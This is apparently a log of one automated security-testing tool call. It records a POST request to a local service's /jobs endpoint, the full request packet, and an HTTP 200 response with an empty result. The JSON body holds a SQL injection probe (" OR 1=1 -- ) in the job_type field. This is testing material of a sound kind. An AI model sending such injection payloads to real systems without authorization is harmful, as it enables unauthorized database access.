# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: double_quote_numeric_or_true
- **Call ID**: 3EQcaS0zJXAPtpFE6TdmOnDLk6C

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "\" OR 1=1 -- "}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (255 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 29

{"job_type": "\" OR 1=1 -- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 145ns, connect: 170.796µs, server: 3.331503ms, total: 3.738676ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:255] saved to /home/djx/yakit-projects/temp/http-request-3950794417.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-1805891133.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:11:36 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
